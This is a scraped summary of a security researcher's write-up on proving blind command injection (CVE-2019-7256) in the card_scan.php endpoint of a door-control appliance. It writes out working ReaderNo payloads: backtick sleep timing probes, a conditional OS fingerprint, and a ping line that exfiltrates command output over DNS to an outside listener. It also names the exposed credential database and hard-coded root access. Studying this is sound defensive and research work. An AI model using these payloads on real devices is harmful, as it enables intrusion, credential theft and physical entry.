# Synack - No Output, No Problem: Proving Blind RCE Over DNS on a Door-Control System (Shea Norwood)
Source: https://www.synack.com/exploits-explained/blind-rce-dns-exfil-door-control-system/
Scraped: 2026-11-29 | Severity Critical | CVE-2019-7256 / CVE-2022-31499 | Nortek Linear eMerge E3 access-control appliance, card_scan.php

## Target type
Physical access-control appliance (badge readers, door unlock, credential DB). `card_scan.php` GET with `No`, `ReaderNo`, `CardFormatNo`. `ReaderNo` (should be numeric) dropped unsanitized into a system command. Endpoint returns a small JSON blob that just ECHOES the values back - no command output, no errors, no visible change = fully blind.

## The textbook blind-proof methodology (the value of this source)
1. **Proportional time oracle:** backtick-wrapped sleep. `ReaderNo=\`sleep 5\`` -> 5.2s response; `\`sleep 10\`` -> 10.2s. Doubling the sleep doubles the response "almost to the millisecond" -> rules out network/coincidence (a single delay is NOT proof; the proportional relationship is).
2. **Conditional fingerprint:** `\`uname | grep Linux && sleep 5\`` -> only delays if the OS is Linux AND the shell logic ran. Timing is the entire tell. Confirms arbitrary execution + platform without a byte of output.
3. **DNS exfil of real output:** `\`ping -c 1 $(whoami).<collab-subdomain>\`` -> the device resolves `lighttpd.<subdomain>` (whoami = lighttpd = web-server user). HTTP request now returns FAST (0.5s) because the wait moved into DNS resolution; the evidence lands on the Collaborator listener. (Randomized casing `lIGhtTpD` is DNS 0x20 encoding, not a broken payload.)

## Why OOB over the in-band template
The public Nuclei/Metasploit template for CVE-2019-7256 confirms in-band (writes a file to a web-readable path, fetches it over HTTP). That fails on an endpoint that never returns output. Blind != unexploitable: timing proves a command ran; DNS carries the data back out, using the one protocol the target can't stay quiet on.

## Impact
Command exec as lighttpd = full appliance compromise -> unencrypted SQLite credential DB (/tmp/SpiderDB/Spider.db), hard-coded root password, physical door/reader control, cardholder data (GDPR/HIPAA/PCI exposure).

## Lesson / pattern
For blind command injection: (1) prove execution with a PROPORTIONAL time oracle (N and 2N), not a single delay; (2) fingerprint with a conditional (`uname|grep Linux && sleep`); (3) exfil output via DNS subdomain labels, base64/hex-encode multi-line output to keep labels valid. IoT/appliance CGI endpoints ("a shell one metacharacter away") are prime. Response returning fast after a DNS payload is expected - the wait moved to resolution.
